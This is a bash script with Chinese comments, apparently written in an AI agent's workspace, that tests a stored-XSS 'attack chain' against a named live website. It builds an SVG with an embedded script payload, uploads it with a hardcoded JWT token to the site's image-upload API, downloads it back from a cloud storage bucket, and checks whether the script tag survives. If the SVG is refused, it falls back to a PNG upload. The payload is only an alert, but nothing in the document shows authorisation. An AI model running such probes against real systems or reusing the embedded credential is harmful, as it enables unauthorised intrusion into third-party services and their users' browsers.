#!/bin/bash
# 攻击链3测试：图片上传 + XSS → 存储型XSS

set -euo pipefail

API_BASE="https://jhapi.baimaojianghu.com"
TOKEN="eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpc3MiOiJqaWFuZ2h1IiwiYXVkIjoiYXBwIiwiaWF0IjoxNzczMjE5MDY2LCJuYmYiOjE3NzMyMTkwNjYsImV4cCI6MTc3MzgyMzg2NiwidWlkIjo4ODg4fQ.jJHbt5uq3GPt4wa03JzhQKoEWkAlZGayN8Vrp-kssgY"

TESTDIR="/root/.openclaw/workspace/memory/xss-test-$(date +%Y%m%d-%H%M%S)"
mkdir -p "$TESTDIR"

echo "=== 攻击链3测试：SVG XSS ==="
echo "测试目录: $TESTDIR"
echo ""

# 1. 创建包含XSS Payload的SVG文件
echo "[1] 创建测试SVG文件..."
cat > "$TESTDIR/test-xss.svg" << 'SVGEOF'
<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
  <circle cx="50" cy="50" r="40" fill="red"/>
  <script type="text/javascript">
    <![CDATA[
      alert('XSS Test - 白帽江湖安全测试');
      console.log('XSS Triggered at: ' + new Date());
    ]]>
  </script>
</svg>
SVGEOF

echo "✓ SVG文件已创建: $TESTDIR/test-xss.svg"
cat "$TESTDIR/test-xss.svg"
echo ""

# 2. 尝试上传SVG文件
echo "[2] 尝试上传SVG文件..."
response=$(curl -s -w "\n%{http_code}" "$API_BASE/index.php/index/upload/image" \
  -H "token: $TOKEN" \
  -F "file=@$TESTDIR/test-xss.svg" \
  2>/dev/null || echo "000")

http_code=$(echo "$response" | tail -1)
body=$(echo "$response" | head -n -1)

echo "HTTP状态码: $http_code"
echo "响应内容:"
echo "$body" | jq '.' 2>/dev/null || echo "$body"
echo ""

# 保存响应
echo "$body" > "$TESTDIR/upload-response.json"

# 3. 检查是否上传成功
if echo "$body" | jq -e '.code == 0' >/dev/null 2>&1; then
  echo "✓ SVG上传成功！"
  image_url=$(echo "$body" | jq -r '.data.url // .data.path // .data')
  echo "图片URL: $image_url"
  echo ""
  
  # 4. 尝试访问上传的SVG
  echo "[3] 访问上传的SVG文件..."
  if [[ "$image_url" == http* ]]; then
    full_url="$image_url"
  else
    full_url="https://baimaojianghu-1252436662.cos.ap-chengdu.myqcloud.com$image_url"
  fi
  
  echo "完整URL: $full_url"
  curl -s "$full_url" > "$TESTDIR/uploaded-svg.svg"
  
  echo "下载的SVG内容:"
  cat "$TESTDIR/uploaded-svg.svg"
  echo ""
  
  # 检查XSS Payload是否被保留
  if grep -q "alert\|script" "$TESTDIR/uploaded-svg.svg"; then
    echo "⚠️ 危险！XSS Payload被保留！"
    echo "✓ 攻击链3可行：SVG文件中的script标签未被过滤"
  else
    echo "✓ 安全：XSS Payload已被过滤或文件被重新编码"
  fi
  
else
  echo "✗ SVG上传失败"
  echo "原因: $(echo "$body" | jq -r '.msg // "未知错误"')"
  echo ""
  
  # 5. 尝试上传普通图片（PNG）
  echo "[4] 尝试上传普通PNG图片..."
  
  # 创建一个简单的PNG图片（1x1像素红色）
  echo "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8DwHwAFBQIAX8jx0gAAAABJRU5ErkJggg==" | base64 -d > "$TESTDIR/test.png"
  
  response=$(curl -s -w "\n%{http_code}" "$API_BASE/index.php/index/upload/image" \
    -H "token: $TOKEN" \
    -F "file=@$TESTDIR/test.png" \
    2>/dev/null || echo "000")
  
  http_code=$(echo "$response" | tail -1)
  body=$(echo "$response" | head -n -1)
  
  echo "HTTP状态码: $http_code"
  echo "响应内容:"
  echo "$body" | jq '.' 2>/dev/null || echo "$body"
  echo ""
  
  if echo "$body" | jq -e '.code == 0' >/dev/null 2>&1; then
    echo "✓ PNG上传成功"
    image_url=$(echo "$body" | jq -r '.data.url // .data.path // .data')
    echo "图片URL: $image_url"
  else
    echo "✗ PNG上传也失败"
    echo "原因: $(echo "$body" | jq -r '.msg // "未知错误"')"
  fi
fi

echo ""
echo "=== 测试完成 ==="
echo "详细日志: $TESTDIR/"
